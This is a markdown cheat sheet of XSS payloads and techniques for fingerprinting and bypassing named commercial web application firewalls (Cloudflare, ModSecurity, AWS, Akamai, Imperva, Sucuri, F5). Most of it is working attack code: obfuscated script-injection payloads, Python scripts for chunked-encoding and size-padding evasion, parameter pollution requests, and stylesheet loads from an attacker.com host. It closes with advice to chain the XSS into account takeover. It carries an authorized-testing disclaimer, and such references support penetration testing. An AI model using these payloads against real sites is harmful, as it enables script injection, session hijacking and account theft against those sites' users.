# WAF Bypass Guide — XSS Evasion Techniques

> Web Application Firewalls (WAFs) are a common defense layer. This guide covers identification, fingerprinting, and systematic bypass techniques for major WAF products and generic evasion methods. All techniques are for authorized security testing only.

---

## Table of Contents

- [WAF Identification](#-waf-identification)
- [Bypass Methodology](#-bypass-methodology)
- [Cloudflare WAF Bypass](#-cloudflare-waf-bypass)
- [ModSecurity / CRS Bypass](#-modsecurity--crs-bypass)
- [AWS WAF Bypass](#-aws-waf-bypass)
- [Akamai WAF Bypass](#-akamai-kona-site-defender-bypass)
- [Imperva Incapsula Bypass](#-imperva-incapsula-bypass)
- [Sucuri Bypass](#-sucuri-waf-bypass)
- [F5 BIG-IP ASM Bypass](#-f5-big-ip-asm-bypass)
- [Generic Bypass Techniques](#-generic-bypass-techniques)
  - [Case Manipulation](#case-manipulation)
  - [Comment Injection](#comment-injection)
  - [Encoding Tricks](#encoding-tricks)
  - [Whitespace Variants](#whitespace-variants)
  - [String Concatenation](#string-concatenation)
  - [Alternate Tags](#alternate-tags)
  - [Unusual Protocols](#unusual-protocols)
  - [Chunked Transfer](#chunked-transfer-encoding)
  - [HTTP Parameter Pollution](#http-parameter-pollution)
  - [Size-based Bypass](#size-based-inspection-bypass)
- [Bypass Testing Checklist](#bypass-testing-checklist)

---

## 🔍 WAF Identification

Before bypassing, identify which WAF you're dealing with:

### Passive Identification (Response Headers)

| WAF | Header / Indicator |
|-----|--------------------|
| **Cloudflare** | `cf-ray`, `cf-cache-status`, `server: cloudflare` |
| **AWS WAF** | `x-amzn-requestid`, `x-amz-cf-id`, block page mentions "AWS" |
| **Akamai** | `x-check-cacheable`, `akamai-grn`, `x-akamai-*` |
| **Imperva Incapsula** | `x-iinfo`, `incap_ses_*` cookies, `visid_incap_*` cookies |
| **Sucuri** | `x-sucuri-id`, `x-sucuri-cache`, block page says "Sucuri" |
| **F5 BIG-IP** | `bigipserver`, `f5-trafficshield`, `TS01*` cookie |
| **ModSecurity** | `mod_security` in response, `NOYB` in block response |
| **Barracuda** | `barra_counter_session` cookie |
| **Wordfence** | Block page mentions "Wordfence", WordPress-specific |

### Active Fingerprinting

Send known WAF-triggering strings and observe:

```bash
# Basic XSS probe
curl -s "https://target.com/?x=<script>alert(1)</script>" -I

# SQLi probe (triggers most WAFs)
curl -s "https://target.com/?x=1'OR'1'='1" -I

# Tool: wafw00f
pip install wafw00f
wafw00f https://target.com

# Tool: identYwaf
python3 identYwaf.py -u "https://target.com/?x=PAYLOAD"
```

### Response Analysis

| Indicator | Likely WAF |
|-----------|-----------|
| HTTP 403 with generic "Access Denied" | ModSecurity / generic |
| HTTP 406 (Not Acceptable) | ModSecurity |
| HTTP 200 but content replaced with block page | Cloudflare, Akamai |
| HTTP 503 | Cloudflare challenge page |
| Redirect to CAPTCHA page | Imperva, Cloudflare |
| Response time significantly higher | WAF processing overhead |
| Connection reset / TCP RST | Network-level WAF |

---

## 🗺️ Bypass Methodology

A systematic approach to WAF evasion:

```
Step 1: IDENTIFY
  ├── Detect WAF product/version
  └── Map which rules fire (403? 406? 200 with block page?)

Step 2: BASELINE
  ├── Find what characters/keywords are blocked
  ├── What is allowed? Test each char: < > " ' ( ) / = onerror alert
  └── Use binary search on payload to isolate the blocked token

Step 3: ENCODE
  ├── URL encode the blocked characters
  ├── HTML entity encode
  ├── Double encode
  └── Unicode normalize

Step 4: ALTERNATE
  ├── Replace blocked tags with working ones (script→svg→img)
  ├── Replace blocked handlers (onerror→ontoggle→onanimationstart)
  └── Replace alert() with confirm(), prompt(), console.log()

Step 5: OBFUSCATE
  ├── Case variation
  ├── Comment injection
  ├── String concatenation
  ├── Whitespace variants
  └── eval(atob(...)) / fromCharCode()

Step 6: CONTEXT ABUSE
  ├── Inject in rarely-inspected parameters
  ├── Try HTTP headers (User-Agent, Referer, X-Forwarded-For)
  ├── Try JSON body parameters
  └── Try multipart form data

Step 7: PROTOCOL ABUSE
  ├── HTTP/2 vs HTTP/1.1 differences
  ├── Chunked transfer encoding
  ├── Content-Encoding confusion
  └── HTTP Parameter Pollution
```

### Isolating the Blocked Token

Use binary search on your payload:

```bash
# Full payload — blocked
<script>alert(1)</script>

# Try first half
<script> — allowed or blocked?

# Try second half  
alert(1)</script> — allowed or blocked?

# Narrow down
# If '<script>' alone is blocked, try alternate tags
# If 'alert' is blocked, try confirm/print/debugger
# If '(' is blocked, try template literals: alert`1`
```

---

## ☁️ Cloudflare WAF Bypass

Cloudflare's WAF is one of the most common. It uses ML-based anomaly detection combined with signatures. It updates frequently, so techniques from 2024-2025 may need adjustment.

### Known Working Bypasses (2025-2026)

**Technique 1: Unknown tags + event handlers**

```html
<!-- Cloudflare often misses event handlers on unknown/rare tags -->
<xss onmouseover=alert(1)>hover</xss>
<x/onmouseover=alert(1)>hover</x>
<x id=y tabindex=1 onfocus=alert(1) autofocus></x>
```

**Technique 2: SVG animation events**

```html
<!-- SVG animate/set events often bypass Cloudflare signatures -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x dur=1s>
<svg><animateMotion onbegin=alert(1) dur=1s>
```

**Technique 3: Details/summary autofiring**

```html
<details/open/ontoggle=alert`1`>
<details open ontoggle=confirm`1`>
<details open ontoggle=print()>
```

**Technique 4: String concatenation in event handlers**

```html
<img src=x onerror="window['ale'+'rt'](1)">
<img src=x onerror="window['\x61\x6c\x65\x72\x74'](1)">
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>
```

**Technique 5: Base64 + atob**

```html
<!-- alert(1) = YWxlcnQoMSk= in base64 -->
<img src=x onerror=eval(atob`YWxlcnQoMSk=`)>
<svg onload=eval(atob`YWxlcnQoMSk=`)>
<details open ontoggle=eval(atob`YWxlcnQoMSk=`)>
```

**Technique 6: HTML entity encoding in event handler value**

```html
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
```

**Technique 7: Cloudflare often misses iframe srcdoc**

```html
<iframe srcdoc="&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;&#x61;&#x6C;&#x65;&#x72;&#x74;&#40;&#49;&#41;&#x3C;&#x2F;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;">
```

**Technique 8: CSS animation + animationstart**

```html
<style>@keyframes x{}</style>
<x style=animation-name:x onanimationstart=alert(1)>
```

**Technique 9: Newlines inside tags**

```html
<img
src=x
onerror=alert(1)>
```

**Technique 10: Cloudflare misses rare attributes on form elements**

```html
<form><button formaction=javascript:alert(1)>click</button></form>
<input type=submit formaction=javascript:alert(1)>
```

### Cloudflare Anti-Bot / Firewall Rules

Note: Cloudflare has both WAF rules and Firewall rules. If WAF bypass works but Firewall blocks you:
- Try spoofing User-Agent to Googlebot
- Try from different IP ranges
- Use HTTP/2 (some rules only apply to HTTP/1.1)

---

## 🛡️ ModSecurity / CRS Bypass

ModSecurity with OWASP Core Rule Set (CRS) is the most common open-source WAF. CRS uses anomaly scoring — payloads need to stay below the threshold.

### CRS Paranoia Levels

| Level | Description | Bypass Difficulty |
|-------|-------------|-------------------|
| PL1 | Default, minimal false positives | Easy |
| PL2 | Balanced | Medium |
| PL3 | Stricter | Hard |
| PL4 | Strictest, many false positives | Very Hard |

### Key Rules to Bypass

- **Rule 941xxx** — XSS rules
- **Rule 941100** — XSS Filter - Category 1 (script tags)
- **Rule 941110** — XSS Filter - Category 2 (event handlers)
- **Rule 941150** — XSS Filter (attribute values)
- **Rule 941200** — XSS vectors using `javascript:` protocol

### Bypass Techniques

**Null bytes (PL1 bypass):**

```
<scri%00pt>alert(1)</scri%00pt>
<img src=x%00onerror=alert(1)>
```

**Comment injection inside event handlers:**

```html
<img src=x onerror="al/**/ert(1)">
<!-- Block comment inside event handler value can bypass some rules -->
```

**Tab/CRLF in attribute values:**

```html
<img src=x onerror="al	ert(1)">  <!-- tab in middle of alert -->
```

**Using less-inspected attributes:**

```html
<!-- CRS mainly checks common attributes; unusual ones may be missed -->
<object data=x:0 onerror=alert(1)>
<math><maction actiontype="statusline" xlink:href="javascript:alert(1)">
```

**Avoiding keyword matches with encoding:**

```html
<!-- CRS looks for "javascript:" literally in many rules -->
<a href="java&#115;cript:alert(1)">

<!-- Encoding the colon -->
<a href="javascript&#58;alert(1)">
```

**Splitting keywords across parameters (HPP):**

```
GET /page?x=<scri&x=pt>alert(1)</scri&x=pt>
```

**Exceeding inspection limits:**

```
# Default: SecRequestBodyLimit 13107200 (12.5MB)
# SecRequestBodyNoFilesLimit 131072 (128KB)
# Prepend 130KB+ of junk before the payload in the body
python3 -c "print('A'*131072 + '<script>alert(1)</script>')"
```

**Bypassing via base64 (if application decodes it):**

```
<!-- If app does: value = base64_decode($_GET['x']) then echoes it -->
?x=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
<!-- = <script>alert(1)</script> -->
<!-- The WAF sees base64, not XSS; the app decodes and reflects it -->
```

**Content-Type confusion:**

```
Content-Type: text/xml
<!-- Some ModSec configurations don't apply HTML body rules to XML content type -->
```

---

## ☁️ AWS WAF Bypass

AWS WAF uses managed rule groups. The XSS-relevant group is `AWSManagedRulesKnownBadInputsRuleSet` and `AWSManagedRulesBotControlRuleSet`.

### AWS WAF Limitations

- Only inspects first 8KB of request body (by default)
- URI is inspected fully
- Headers have a limit too
- Does NOT handle HTTP/2 trailer headers
- JSON body inspection is optional

### Bypass Techniques

**Exceed body inspection limit:**

```python
import requests

padding = 'A' * 8200  # Exceed 8KB limit
payload = '<script>alert(1)</script>'
data = {'legit_param': padding, 'vuln_param': payload}
requests.post('https://target.com/api', data=data)
```

**Case variation (AWS managed rules are signature-based):**

```html
<ScRiPt>alert(1)</ScRiPt>
<IFRAME SRC=javascript:alert(1)>
```

**SVG — often not in AWS XSS rule group:**

```html
<svg><script>alert(1)</script></svg>
<svg onload=alert(1)>
```

**Using lesser-known event handlers:**

```html
<!-- AWS rules focus on common handlers -->
<details open ontoggle=alert(1)>
<x onanimationstart=alert(1) style="animation:x 1s">
```

**iframe srcdoc bypass:**

```html
<iframe srcdoc="<script>alert(1)</script>">
```

**JSON body with XSS (if JSON inspection disabled):**

```http
POST /api/update HTTP/1.1
Content-Type: application/json

{"name": "<script>alert(1)</script>"}
```

**GraphQL queries (often not WAF-inspected):**

```graphql
mutation {
  updateUser(name: "<script>alert(1)</script>") {
    id
  }
}
```

**XML body (if XML inspection not enabled):**

```xml
POST /api HTTP/1.1
Content-Type: application/xml

<?xml version="1.0"?><root><name><script>alert(1)</script></name></root>
```

---

## 🌐 Akamai Kona Site Defender Bypass

Akamai's enterprise WAF. Very mature and regularly updated.

### Akamai Bypass Techniques

**Unusual tag combinations:**

```html
<!-- Akamai focuses on high-confidence signatures -->
<form><button formaction=javascript:alert(1)>X</button></form>
```

**SVG with animate element:**

```html
<svg xmlns='http://www.w3.org/2000/svg'>
<animate onbegin='alert(1)' attributeName='x' dur='1s'>
</svg>
```

**XSS via CSS import (data exfiltration only):**

```html
<style>@import 'https://attacker.com/xss.css'</style>
```

**Obfuscated javascript: URL:**

```html
<a href="javascript&#58;&#x61;lert&#40;1&#41;">click</a>
```

**Object element with data URI:**

```html
<object data="data:text/html,<script>alert(1)</script>">
```

**Unicode normalization (if Akamai normalizes before matching):**

```html
<!-- Fullwidth characters that normalize to ASCII: -->
＜script＞alert(1)＜/script＞
<!-- U+FF1C = ＜, U+FF1E = ＞ -->
```

**Encoding mismatch (BOM injection):**

```
<!-- Prepend UTF-16 BOM to confuse charset detection -->
%EF%BB%BF<script>alert(1)</script>
```

---

## 🔷 Imperva Incapsula Bypass

Imperva uses reputation-based + signature detection.

### Bypass Techniques

**Uncommon HTML elements:**

```html
<isindex type=image src=1 onerror=alert(1)>
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
```

**SVG-specific vectors:**

```html
<svg><use href="#" onmouseover=alert(1)>hover</use></svg>
```

**XLink namespace (SVG):**

```html
<svg><a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)"><text y="1em">click</text></a></svg>
```

**HTML5 obscure attributes:**

```html
<video controls onplay=alert(1)><source src=valid.mp4></video>
<audio onloadeddata=alert(1)><source src=valid.mp3></audio>
```

**Imperva often misses these contextual payloads:**

```html
<!-- In CSS context: -->
<style>body{background:url('javascript:alert(1)')}</style>

<!-- Via -moz-binding (very old Firefox): -->
<div style="-moz-binding:url(//attacker.com/xss.xml#xss)">
```

---

## 💚 Sucuri WAF Bypass

Sucuri is popular for WordPress. Often less sophisticated than enterprise WAFs.

### Bypass Techniques

```html
<!-- Basic case variation often works against Sucuri -->
<ScRiPt>alert(1)</ScRiPt>

<!-- SVG with various events -->
<svg onload=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x>

<!-- Obfuscated event handlers -->
<img src=x onerror=eval(atob`YWxlcnQoMSk=`)>

<!-- URL encoding -->
<img src=x o%6eerror=alert(1)>

<!-- Tab in handler name (some parsers allow) -->
<img src=x on	error=alert(1)>
```

---

## 🔴 F5 BIG-IP ASM Bypass

F5 BIG-IP Application Security Manager is enterprise-grade.

### Bypass Techniques

**Signature evasion via encoding:**

```html
<img src=x onerror="\u0061\u006c\u0065\u0072\u0074(1)">
```

**Uncommon protocol:**

```html
<iframe src="vbscript:msgbox(1)">  <!-- IE only -->
```

**Multi-part encoding:**

```html
<scr%09ipt>alert(1)</script>
<!-- %09 = tab character -->
```

**Mixed encoding layers:**

```html
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>
```

**HTML comment bypass:**

```html
<!--[if IE]><script>alert(1)</script><![endif]-->
<!-- F5 may not parse IE conditional comments -->
```

---

## 🔧 Generic Bypass Techniques

These techniques work against multiple WAF products:

### Case Manipulation

```html
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
<Script>alert(1)</Script>

<!-- Event handler case -->
<img src=x OnErRoR=alert(1)>
<img src=x ONERROR=alert(1)>
<SVG ONLOAD=alert(1)>
```

---

### Comment Injection

HTML and JavaScript allow comments in surprising places:

```html
<!-- HTML comment inside tag (browser ignores comment, processes tag) -->
<script<!-- comment -->type=text/javascript>alert(1)</script>

<!-- HTML comment between attributes (not valid but browsers handle it) -->
<img src=x <!-- onerror=alert(1)> -->
<!-- Note: this specific variant may not work, depends on parser -->

<!-- JavaScript comment inside event handler value -->
<img src=x onerror="al/**/ert(1)">
<img src=x onerror="a//comment%0Alert(1)">

<!-- Conditional comments (IE) -->
<!--[if gte IE 8]><script>alert(1)</script><![endif]-->
```

---

### Encoding Tricks

```html
<!-- HTML entity encoding in attribute values -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">
<!-- = alert(1) -->

<!-- Hex HTML entities -->
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">

<!-- Zero-padded entities -->
<img src=x onerror="&#000097lert(1)">

<!-- Unicode escape in event handler (JS context) -->
<img src=x onerror="\u0061lert(1)">

<!-- Decimal + hex mix -->
<img src=x onerror="&#97l&#101rt(1)">

<!-- URL encoding of event handler characters -->
<img src=x o%6eerror=alert(1)>     <!-- %6e = 'n' in 'onerror' -->

<!-- Double URL encoding (when app decodes twice) -->
<img src=x o%256eerror=alert(1)>   <!-- %25 = %, so %256e → %6e → n -->

<!-- Base64 with atob -->
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>

<!-- fromCharCode -->
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>

<!-- Hex encoding of full payload -->
<img src=x onerror=eval('\x61\x6c\x65\x72\x74\x28\x31\x29')>

<!-- Octal encoding (non-strict mode JS) -->
<img src=x onerror=eval('\141\154\145\162\164\50\61\51')>
```

---

### Whitespace Variants

Different whitespace characters act as attribute separators:

| Character | Hex | Name |
|-----------|-----|------|
| Space | 0x20 | Regular space |
| Tab | 0x09 | Horizontal tab |
| Newline | 0x0A | Line feed |
| Carriage Return | 0x0D | CR |
| Form Feed | 0x0C | FF |
| Vertical Tab | 0x0B | VT |
| Non-breaking space | 0xA0 | NBSP (not valid HTML separator) |

```html
<!-- Tab between attributes -->
<img	src=x	onerror=alert(1)>

<!-- Newline between attributes -->
<img
src=x
onerror=alert(1)>

<!-- CR between attributes -->
<img src=x&#13;onerror=alert(1)>

<!-- Form feed (0x0C) -->
<img src=x&#12;onerror=alert(1)>

<!-- Slash as space alternative -->
<img/src=x/onerror=alert(1)>

<!-- Tab in event handler value (breaks some string matching) -->
<img src=x onerror="alert&#9;(1)">
```

---

### String Concatenation

Avoid detection by breaking keywords into parts that are joined at runtime:

```javascript
// String concatenation
<img src=x onerror="window['ale'+'rt'](1)">
<img src=x onerror="window['al'+'er'+'t'](1)">

// Array join
<img src=x onerror="window[['ale','rt'].join('')](1)">

// Template literals
<img src=x onerror="window[`ale${`rt`}`](1)">

// Computed property access
<script>window['al\x65rt'](1)</script>

// Using top/self/window interchangeably
<img src=x onerror="self['alert'](1)">
<img src=x onerror="top['alert'](1)">
<img src=x onerror="globalThis['alert'](1)">

// Location-based execution (avoids 'alert' completely)
<img src=x onerror="location='javascript:alert(1)'">

// Eval with concat
<img src=x onerror="eval('al'+'ert(1)')">

// Function constructor
<img src=x onerror="Function('alert(1)')()">
<img src=x onerror="(new Function('alert(1)'))()">

// setTimeout with string (evals the string)
<img src=x onerror="setTimeout('alert(1)',0)">
```

---

### Alternate Tags

When `<script>` is blocked, use other HTML elements:

```html
<!-- Primary alternatives (fire without user interaction) -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<object data=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>

<!-- Secondary alternatives (fire without user interaction) -->
<link rel=stylesheet href=x onerror=alert(1)>
<iframe src=x onload=alert(1)>
<body onload=alert(1)>

<!-- Require user interaction -->
<x onmouseover=alert(1)>hover</x>
<div onclick=alert(1)>click</div>
<a href=# onmouseover=alert(1)>link</a>

<!-- Very unusual but valid -->
<keygen autofocus onfocus=alert(1)>   <!-- deprecated, Chrome removed -->
<isindex action=javascript:alert(1) type=image> <!-- very old -->
<marquee onstart=alert(1)>text</marquee> <!-- deprecated -->
<bgsound src=x onerror=alert(1)>   <!-- IE only -->
```

---

### Unusual Protocols

```html
<!-- javascript: protocol -->
<a href="javascript:alert(1)">click</a>

<!-- With whitespace before protocol (some parsers strip it) -->
<a href="  javascript:alert(1)">click</a>
<a href="&#9;javascript:alert(1)">click</a>   <!-- tab -->
<a href="&#10;javascript:alert(1)">click</a>  <!-- newline -->
<a href="&#13;javascript:alert(1)">click</a>  <!-- CR -->

<!-- javascript: with case variation -->
<a href="JaVaScRiPt:alert(1)">click</a>
<a href="JAVASCRIPT:alert(1)">click</a>

<!-- javascript: with URL encoding -->
<a href="java%73cript:alert(1)">click</a>     <!-- %73 = s -->
<a href="javas%63ript:alert(1)">click</a>     <!-- %63 = c -->

<!-- javascript: with HTML entities -->
<a href="&#106;avascript:alert(1)">click</a>  <!-- j = &#106; -->
<a href="javascript&#58;alert(1)">click</a>   <!-- : = &#58; -->

<!-- vbscript: (IE only) -->
<a href="vbscript:msgbox(1)">click</a>

<!-- data: URIs -->
<iframe src="data:text/html,<script>alert(1)</script>">
<object data="data:text/html,<script>alert(1)</script>">
<a href="data:text/html,<script>alert(1)</script>">click</a>
```

---

### Chunked Transfer Encoding

HTTP/1.1 chunked transfer encoding splits the request body into chunks. Some WAFs inspect chunks individually, missing payloads split across chunk boundaries:

```http
POST /search HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded

3
q=<
7
script>
8
alert(1
2
)<
9
/script>
0

```

This sends `q=<script>alert(1)</script>` but split across 5 chunks. A WAF that inspects each chunk separately sees `<`, `script>`, `alert(1`, `)<`, `/script>` — none of which are complete XSS signatures.

**Automating chunked bypass:**

```python
import socket

def chunked_request(host, path, payload):
    chunks = [payload[i:i+3] for i in range(0, len(payload), 3)]
    body = ''
    for chunk in chunks:
        body += f'{len(chunk):x}\r\n{chunk}\r\n'
    body += '0\r\n\r\n'
    
    req = f'POST {path} HTTP/1.1\r\n'
    req += f'Host: {host}\r\n'
    req += 'Transfer-Encoding: chunked\r\n'
    req += 'Content-Type: application/x-www-form-urlencoded\r\n'
    req += f'\r\n{body}'
    
    s = socket.create_connection((host, 80))
    s.send(req.encode())
    return s.recv(4096)
```

---

### HTTP Parameter Pollution

Send the same parameter multiple times. The WAF may only inspect the first occurrence while the backend uses the last:

```
GET /search?q=harmless&q=<script>alert(1)</script>

# Or:
POST /search
q=harmless&q=<script>alert(1)</script>
```

Backend behavior varies:
- PHP: `$_GET['q']` = last value
- ASP.NET: `Request.QueryString["q"]` = comma-joined values
- Node.js (qs): `req.query.q` = array
- Java: `request.getParameter("q")` = first value

**Split across parameters:**

```
GET /search?q=%3Cscr&q=ipt%3Ealert(1)%3C/scr&q=ipt%3E
```

The WAF sees three separate `q` parameters with fragmented values. If the backend concatenates them: `<script>alert(1)</script>`.

---

### Size-based Inspection Bypass

Most WAFs have a size limit on what they inspect:

| WAF | Default Body Inspection Limit |
|-----|-------------------------------|
| ModSecurity | 128KB (adjustable) |
| AWS WAF | 8KB (body), 8KB (cookies) |
| Cloudflare | ~128KB |
| Akamai | Varies by config |

**Strategy:** Prepend junk data to push the payload past the inspection limit.

```python
import requests

# Push payload past 8KB inspection limit (for AWS WAF)
junk = 'A' * 8200
payload = '<script>alert(1)</script>'

# Method 1: Extra parameter
data = f'big_param={junk}&vuln_param={payload}'

# Method 2: Padded value
data = f'vuln_param={"A" * 8200 + payload}'

requests.post('https://target.com/page', data=data)
```

---

## ✅ Bypass Testing Checklist

Use this when systematically testing a WAF:

### Phase 1: Reconnaissance

- [ ] Identify WAF product (wafw00f / response headers / block page)
- [ ] Determine HTTP versions accepted (HTTP/1.1, HTTP/2)
- [ ] Test which response code WAF returns (403, 406, 503, 200+block)
- [ ] Test which request parts are inspected (URI, body, headers, cookies)
- [ ] Determine body inspection size limit

### Phase 2: Character Testing

Test each character individually:

```bash
for char in '<' '>' '"' "'" '(' ')' '/' '=' '{' '}' '`' '\'; do
  curl -s "https://target.com/?x=TEST${char}TEST" | grep -i "blocked\|access denied\|403"
done
```

- [ ] `<` — filtered or allowed?
- [ ] `>` — filtered?
- [ ] `(` `)` — filtered?
- [ ] `"` `'` — filtered?
- [ ] `alert` keyword — filtered?
- [ ] `script` keyword — filtered?
- [ ] `onerror` keyword — filtered?
- [ ] `javascript` keyword — filtered?

### Phase 3: Encoding Testing

For each blocked character/keyword:

- [ ] URL encode: `%3C` for `<`
- [ ] Double URL encode: `%253C`
- [ ] HTML entity: `&#60;` or `&#x3C;` or `&lt;`
- [ ] Unicode: `\u003c`
- [ ] Null byte: `%00` before/after

### Phase 4: Alternative Payloads

- [ ] Try `<svg>` instead of `<script>`
- [ ] Try `<details open ontoggle=...>` 
- [ ] Try `<input autofocus onfocus=...>`
- [ ] Try `onerror` on `<img src=x>`
- [ ] Try `onanimationstart` with CSS
- [ ] Replace `alert` with `confirm` / `print` / `debugger`
- [ ] Replace `alert(1)` with `alert\`1\``  (template literal)
- [ ] Try `eval(atob('base64_payload'))`

### Phase 5: Request Manipulation

- [ ] Try chunked transfer encoding
- [ ] Try HTTP parameter pollution
- [ ] Try payload in User-Agent header
- [ ] Try payload in Referer header
- [ ] Try payload in custom headers
- [ ] Try payload in cookie values
- [ ] Try JSON body (if app accepts JSON)
- [ ] Try XML body
- [ ] Pad body to exceed inspection limit

### Phase 6: Confirmation

When bypass works:
- [ ] Confirm execution with `alert(document.domain)`
- [ ] Confirm payload is from the correct origin
- [ ] Document the bypass technique
- [ ] Test for stored XSS (more impactful)
- [ ] Chain with CSRF / account takeover

---

*See [README.md](../README.md) for full XSS cheatsheet | [polyglots.md](polyglots.md) for multi-context payloads*